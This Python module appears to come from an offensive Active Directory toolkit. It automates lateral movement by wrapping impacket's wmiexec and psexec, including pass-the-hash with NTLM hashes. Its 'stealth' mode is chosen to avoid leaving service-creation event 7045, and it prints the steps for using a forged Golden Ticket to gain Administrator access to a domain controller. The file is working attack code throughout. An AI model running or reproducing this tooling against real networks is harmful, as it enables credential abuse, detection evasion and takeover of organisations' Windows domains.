import subprocess
from pathlib import Path
from rich.console import Console
from .opsec import print_phase_info

console = Console()


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.stdout:
        console.print(r.stdout, end="")
    if r.returncode != 0 and r.stderr:
        console.print(f"[red]{r.stderr}[/red]", end="")
    return r.returncode, r.stdout, r.stderr


def move_lateral(domain: str, target: str, user: str,
                 password: str | None, ntlm_hash: str | None,
                 mode: str, command: str | None = None,
                 dry_run: bool = False) -> None:
    print_phase_info("lateral", mode)

    if mode == "stealth":
        _wmiexec(domain, target, user, password, ntlm_hash, command, dry_run)
    else:
        _psexec(domain, target, user, password, ntlm_hash, command, dry_run)


def _wmiexec(domain: str, target: str, user: str,
             password: str | None, ntlm_hash: str | None,
             command: str | None, dry_run: bool) -> None:
    console.print("[cyan][*] WMIExec — sem criação de serviço (sem event 7045)[/cyan]")
    creds = _creds_arg(domain, user, password, ntlm_hash)
    cmd = ["impacket-wmiexec"]
    if ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]
    cmd.append(f"{creds}@{target}")
    if command:
        cmd.append(command)
    _run(cmd, dry_run)


def _psexec(domain: str, target: str, user: str,
            password: str | None, ntlm_hash: str | None,
            command: str | None, dry_run: bool) -> None:
    console.print("[yellow][*] PsExec — cria serviço temporário (event 7045 esperado)[/yellow]")
    creds = _creds_arg(domain, user, password, ntlm_hash)
    cmd = ["impacket-psexec"]
    if ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]
    cmd.append(f"{creds}@{target}")
    if command:
        cmd.append(command)
    _run(cmd, dry_run)


def use_golden_ticket(ccache: Path, domain: str, dc_fqdn: str,
                      dry_run: bool = False) -> None:
    console.print(f"\n[bold cyan][*] Usar Golden Ticket para acesso ao DC[/bold cyan]")
    console.print(f"[cyan]    export KRB5CCNAME={ccache}[/cyan]")
    console.print(f"[dim]    impacket-psexec -k -no-pass {domain}/Administrator@{dc_fqdn}[/dim]")
    if not dry_run:
        console.print("[yellow][!] Execução de psexec com Golden Ticket requer shell interativo.[/yellow]")
        console.print(f"[yellow]    Execute manualmente:[/yellow]")
        console.print(f"    export KRB5CCNAME={ccache}")
        console.print(f"    impacket-psexec -k -no-pass {domain}/Administrator@{dc_fqdn}")


def _creds_arg(domain: str, user: str, password: str | None, ntlm_hash: str | None) -> str:
    if password:
        return f"{domain}/{user}:{password}"
    return f"{domain}/{user}"


def _split_hash(h: str) -> tuple[str, str]:
    if ":" in h:
        parts = h.split(":")
        if len(parts) == 2:
            return parts[0] or "aad3b435b51404eeaad3b435b51404ee", parts[1]
        return parts[0], parts[-1]
    return "aad3b435b51404eeaad3b435b51404ee", h
